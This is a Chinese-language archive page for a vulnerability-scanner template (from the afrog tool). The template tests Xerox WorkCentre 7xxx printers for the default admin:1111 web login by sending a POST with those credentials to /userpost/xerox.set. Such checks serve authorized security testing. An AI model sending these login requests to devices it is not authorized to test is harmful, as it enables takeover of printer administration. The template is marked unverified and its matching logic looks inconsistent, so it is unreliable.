---
title: 'xerox-workcentre7-default-password: Xerox WorkCentre 7xxx - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Xerox WorkCentre 7
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/xerox-workcentre7-default-password.yaml
biupoc_url: https://poc.biu.life/ti/5BJ9LJ2YiOc4wcjoa0OxewXO69Jqxu3qYEZz2a_fGdVThpxgALuLW4HPYhIPDIdgXxjzHtYpwrWba2AMcIRkIbdogoN-D4NYVSmfjJa4bKiem3bcfDM
references:
- https://www.support.xerox.com/en-us/article/KB0136271
- https://www.support.xerox.com/en-us/article/en/1337191
- https://www.support.xerox.com/en-us/article/KB0028659
- https://www.support.xerox.com/en-gd/article/KB0029017
- https://www.vennercorp.com/blog/2014/04/13/all-default-xerox-admin-passwords/
- https://www.scribd.com/document/72220254/Xerox-Passwords
- https://www.reddit.com/r/Xerox/comments/1oiohgb/the_default_administrator_password_centreware/
- https://www.youtube.com/watch?v=hWTwmZJ603o
- https://www.youtube.com/watch?v=j-DW6_0nbtQ
- https://www.support.xerox.com/en-us/article/KB0235089
---

# xerox-workcentre7-default-password: Xerox WorkCentre 7xxx - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5BJ9LJ2YiOc4wcjoa0OxewXO69Jqxu3qYEZz2a_fGdVThpxgALuLW4HPYhIPDIdgXxjzHtYpwrWba2AMcIRkIbdogoN-D4NYVSmfjJa4bKiem3bcfDM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Xerox WorkCentre 7
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Testing default credentials admin:1111 on Xerox WorkCentre 7xxx printer.

## PoC

```yaml
id: xerox-workcentre7-default-password

info:
  name: Xerox WorkCentre 7xxx - Default Login
  author: MiroslavSotak
  severity: high
  verified: false
  description: |-
    Testing default credentials admin:1111 on Xerox WorkCentre 7xxx printer.
  tags: xerox,default-login
  created: 2023/06/24

rules:
  r0:
    request:
      method: POST
      path: /userpost/xerox.set
      body: _fun_function=HTTP_Authenticate_fn&NextPage=%2Fproperties%2Fauthentication%2FluidLogin.php&webUsername=admin&webPassword=1111&frmaltDomain=default
    expression: response.status == 200 && response.body.bcontains(b'window.opener.top.location.pathname') && response.body.bcontains(b'Xerox Corporation')  && (response.body.bcontains(b'invalid') || response.body.bcontains(b'errmsg'))
expression: r0()
```

独立文件：[`pocs/2025/2025_xerox-workcentre7-default-password-xerox-workcentre-7xxx-default-login.yaml`](../../pocs/2025/2025_xerox-workcentre7-default-password-xerox-workcentre-7xxx-default-login.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/xerox-workcentre7-default-password.yaml
- https://www.support.xerox.com/en-us/article/KB0136271
- https://www.support.xerox.com/en-us/article/en/1337191
- https://www.support.xerox.com/en-us/article/KB0028659
- https://www.support.xerox.com/en-gd/article/KB0029017
- https://www.vennercorp.com/blog/2014/04/13/all-default-xerox-admin-passwords/
- https://www.scribd.com/document/72220254/Xerox-Passwords
- https://www.reddit.com/r/Xerox/comments/1oiohgb/the_default_administrator_password_centreware/
- https://www.youtube.com/watch?v=hWTwmZJ603o
- https://www.youtube.com/watch?v=j-DW6_0nbtQ
- https://www.support.xerox.com/en-us/article/KB0235089
